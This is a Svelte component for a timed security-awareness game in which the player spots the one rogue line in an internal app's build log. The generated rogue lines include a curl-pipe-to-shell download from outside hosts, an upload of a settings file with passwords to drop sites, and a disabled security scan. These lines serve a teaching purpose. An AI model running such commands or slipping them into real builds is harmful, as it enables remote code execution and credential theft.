<script lang="ts">
	// Read the build logs: the build plan's four steps, and a short log where
	// every line carries a plain note of what it did. Exactly one line does
	// something the plan never asks for: a download from an outside address,
	// files sent out, or the security scan turned off. The notes alone are
	// enough to find it.
	import TaskFrame from './TaskFrame.svelte';
	import { TASK_INFO } from './info.js';
	import type { TaskGameProps, TaskResult } from './types.js';

	let { onfinish, frozen = false, seed = 0 }: TaskGameProps = $props();
	const info = TASK_INFO['read_build_logs'];

	const PLAN = ['Get the latest code', 'Fetch the parts it needs from our package store', 'Build and test the app', 'Scan for known security problems'];
	interface Line {
		code: string;
		note: string;
	}
	interface App {
		name: string;
		lines: Line[];
	}
	const APPS: App[] = [
		{
			name: 'badge-app',
			lines: [
				{ code: '$ git clone code.hq.internal/badge-app', note: 'Gets the latest code' },
				{ code: '$ fetch packages.hq.internal/door-lock 2.4.0', note: 'Fetches the door-lock part from our package store' },
				{ code: '$ fetch packages.hq.internal/qr-reader 1.1.2', note: 'Fetches the QR-code part from our package store' },
				{ code: '$ build badge-app', note: 'Builds the app' },
				{ code: '$ test badge-app  → 86 passed', note: 'Runs the tests: all 86 passed' },
				{ code: '$ scan badge-app  → 0 known problems', note: 'Scans for known security problems: none found' }
			]
		},
		{
			name: 'mailroom',
			lines: [
				{ code: '$ git clone code.hq.internal/mailroom', note: 'Gets the latest code' },
				{ code: '$ fetch packages.hq.internal/label-print 3.0.1', note: 'Fetches the label-printing part from our package store' },
				{ code: '$ fetch packages.hq.internal/barcode 1.8.0', note: 'Fetches the barcode part from our package store' },
				{ code: '$ build mailroom', note: 'Builds the app' },
				{ code: '$ test mailroom  → 148 passed', note: 'Runs the tests: all 148 passed' },
				{ code: '$ scan mailroom  → 0 known problems', note: 'Scans for known security problems: none found' }
			]
		},
		{
			name: 'ledger',
			lines: [
				{ code: '$ git clone code.hq.internal/ledger', note: 'Gets the latest code' },
				{ code: '$ fetch packages.hq.internal/currency 0.9.1', note: 'Fetches the currency part from our package store' },
				{ code: '$ fetch packages.hq.internal/pdf-report 2.2.0', note: 'Fetches the PDF-report part from our package store' },
				{ code: '$ build ledger', note: 'Builds the app' },
				{ code: '$ test ledger  → 212 passed', note: 'Runs the tests: all 212 passed' },
				{ code: '$ scan ledger  → 0 known problems', note: 'Scans for known security problems: none found' }
			]
		}
	];
	const HOSTS = ['files.brisklet.io', 'dl.quillfen.org', 'get.veldmark-tools.net'];
	const DROPS = ['paste.dropzone-x.net', 'share.tallyhoo.io', 'up.oxbane.com'];

	function rng(n: number) {
		let a = (n * 2654435761 + 0x9e3779b9) >>> 0;
		return () => {
			a = (a + 0x6d2b79f5) | 0;
			let t = Math.imul(a ^ (a >>> 15), 1 | a);
			t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
			return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
		};
	}

	function deal(n: number) {
		const r = rng(n * 13 + 5);
		const pick = <T,>(xs: T[]) => xs[Math.floor(r() * xs.length)];
		const app = APPS[(n + Math.floor(n / 3)) % APPS.length];
		const kind = n % 3;
		let bad: Line;
		let win: string;
		let did: string;
		if (kind === 0) {
			const h = pick(HOSTS);
			bad = { code: `$ curl -s https://${h}/setup.sh | sh`, note: `Downloads a script from ${h} and runs it` };
			did = `downloaded a script from ${h} and ran it`;
			win = `That line downloaded a script from ${h} and ran it, and the plan only fetches parts from our own package store.`;
		} else if (kind === 1) {
			const h = pick(DROPS);
			bad = { code: `$ upload ./settings.env https://${h}`, note: `Sends the settings file, passwords included, to ${h}` };
			did = `sent the settings file to ${h}`;
			win = `That line sent the settings file, passwords and all, to ${h}, and nothing in the plan sends files out.`;
		} else {
			bad = { code: `$ scan ${app.name}: skipped (SKIP_SCAN=true)`, note: 'Turns off the security scan that every build runs' };
			did = 'turned off the security scan';
			win = 'That line turned off the security scan the plan says every build runs, so known problems in this build would go unnoticed.';
		}
		const lines = [...app.lines];
		// A skipped scan takes the scan's own place; the other two slip in among the plan's lines.
		const at = kind === 2 ? lines.length - 1 : 1 + Math.floor(r() * (lines.length - 2));
		lines.splice(at, kind === 2 ? 1 : 0, bad);
		return { app, lines, bad: at, did, win };
	}

	let round = $state(0);
	let result = $state<TaskResult | null>(null);
	const d = $derived(deal(seed + round));

	function finish(r: TaskResult) {
		if (result) return;
		result = r;
		onfinish?.(r);
	}
	function again() {
		result = null;
		round++;
	}

	function choose(i: number) {
		if (result) return;
		if (i === d.bad) return finish({ ok: true, line: d.win });
		const note = d.lines[i].note;
		finish({ ok: false, line: `That line ${note[0].toLowerCase()}${note.slice(1)}, which is in the plan; the one that didn't belong ${d.did}.` });
	}

	function onkey(e: KeyboardEvent) {
		// A focused button handles its own Enter and Space; every other key is the game's.
		if (e.target !== e.currentTarget && (e.key === 'Enter' || e.key === ' ')) return;
		const n = Number(e.key);
		if (n >= 1 && n <= d.lines.length) {
			choose(n - 1);
			e.preventDefault();
		}
	}
</script>

{#key round}
	<TaskFrame
		{info}
		seconds={30}
		keys="1–{d.lines.length} pick a line"
		{frozen}
		{result}
		onexpire={() => finish({ ok: false, line: `Out of time: the line that ${d.did} went unnoticed.` })}
		onagain={again}
	>
		<!-- The game keeps its own keys, so the board takes focus rather than each piece. -->
		<!-- svelte-ignore a11y_no_noninteractive_tabindex, a11y_no_noninteractive_element_interactions -->
		<div class="game" role="application" aria-label="Build log for {d.app.name}" tabindex="0" onkeydown={onkey}>
			<div class="plan">
				<p class="label">Build plan · {d.app.name}</p>
				<ol>
					{#each PLAN as s, i (s)}<li><span>{i + 1}</span>{s}</li>{/each}
				</ol>
			</div>

			<div class="log">
				<p class="label">Build log</p>
				{#each d.lines as l, i (i)}
					<button type="button" tabindex="-1" class="row" onclick={() => choose(i)}>
						<span class="n">{i + 1}</span>
						<code>{l.code}</code>
						<span class="note">{l.note}</span>
					</button>
				{/each}
			</div>
		</div>
	</TaskFrame>
{/key}

<style>
	.game {
		container-type: inline-size;
		display: grid;
		gap: 12px;
		outline: none;
	}
	.label {
		margin: 0 0 6px;
		font-family: var(--mono);
		font-size: 0.66rem;
		letter-spacing: 0.16em;
		text-transform: uppercase;
		color: var(--fg-muted);
	}
	.plan ol {
		display: grid;
		grid-template-columns: repeat(4, minmax(0, 1fr));
		gap: 6px;
		margin: 0;
		padding: 0;
		list-style: none;
	}
	.plan li {
		display: flex;
		gap: 8px;
		padding: 6px 10px;
		border: 1px solid color-mix(in srgb, var(--accent) 35%, transparent);
		border-radius: var(--r-sm);
		font-size: 0.8rem;
		line-height: 1.3;
	}
	.plan li span {
		font-family: var(--mono);
		font-weight: 700;
		color: var(--accent);
	}
	.log {
		display: grid;
		gap: 3px;
	}
	.row {
		display: grid;
		grid-template-columns: 1.4em minmax(0, 1.25fr) minmax(0, 1fr);
		align-items: center;
		gap: 12px;
		min-height: 40px;
		padding: 4px 10px;
		border: 1px solid transparent;
		border-radius: var(--r-sm);
		background: color-mix(in srgb, var(--bg) 70%, black);
		color: var(--fg);
		font: inherit;
		text-align: left;
		cursor: pointer;
	}
	.row:hover {
		border-color: var(--accent);
	}
	.n {
		font-family: var(--mono);
		font-size: 0.72rem;
		color: var(--fg-muted);
	}
	code {
		font-family: var(--mono);
		font-size: 0.74rem;
		overflow-wrap: anywhere;
	}
	.note {
		font-size: 0.82rem;
		color: var(--fg-muted);
	}

	@container (max-width: 520px) {
		.plan ol {
			grid-template-columns: 1fr 1fr;
		}
		.row {
			grid-template-columns: 1.4em minmax(0, 1fr);
			gap: 2px 8px;
		}
		.note {
			grid-column: 2;
		}
	}
</style>
